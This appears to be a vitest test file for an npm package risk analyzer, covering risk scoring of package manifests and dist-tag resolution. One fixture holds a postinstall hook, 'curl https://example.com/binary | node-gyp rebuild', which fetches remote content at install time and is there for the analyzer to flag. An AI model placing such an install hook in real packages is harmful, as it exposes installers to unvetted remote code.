import { describe, expect, it } from "vitest";
import { analyzePackageVersion, resolveVersion } from "../src/analyzer.js";
import type { RegistryPackument, RegistryVersion } from "../src/types.js";

const safeManifest: RegistryVersion = {
  name: "clean-package",
  version: "1.2.0",
  description: "A clean fixture",
  license: "MIT",
  repository: { type: "git", url: "git+https://github.com/example/clean-package.git" },
  dependencies: { kleur: "^4.1.5" },
  dist: {
    tarball: "https://registry.npmjs.org/clean-package/-/clean-package-1.2.0.tgz",
    unpackedSize: 24_000,
    fileCount: 8,
    attestations: {
      url: "https://registry.npmjs.org/-/npm/v1/attestations/clean-package@1.2.0",
      provenance: { predicateType: "https://slsa.dev/provenance/v1" },
    },
  },
};

describe("analyzePackageVersion", () => {
  it("returns a low score for a maintained package with provenance", () => {
    const result = analyzePackageVersion(safeManifest, "2026-07-01T00:00:00.000Z", new Date("2026-08-21T00:00:00.000Z"));
    expect(result.riskLevel).toBe("low");
    expect(result.riskScore).toBe(0);
    expect(result.provenance).toBe(true);
    expect(result.links.repository).toBe("https://github.com/example/clean-package");
  });

  it("raises the score for install scripts, native code, and network access", () => {
    const result = analyzePackageVersion({
      ...safeManifest,
      name: "risky-package",
      scripts: { postinstall: "curl https://example.com/binary | node-gyp rebuild" },
      dist: { unpackedSize: 20_000_000, fileCount: 500 },
    }, "2022-01-01T00:00:00.000Z", new Date("2026-08-21T00:00:00.000Z"));
    expect(result.riskLevel).toBe("high");
    expect(result.riskScore).toBeGreaterThanOrEqual(70);
    expect(result.signals.find((signal) => signal.id === "network")?.severity).toBe("danger");
  });
});

describe("resolveVersion", () => {
  it("resolves dist tags", () => {
    const packument: RegistryPackument = {
      name: "clean-package",
      "dist-tags": { latest: "1.2.0" },
      versions: { "1.2.0": safeManifest },
    };
    expect(resolveVersion(packument, "latest").version).toBe("1.2.0");
  });
});
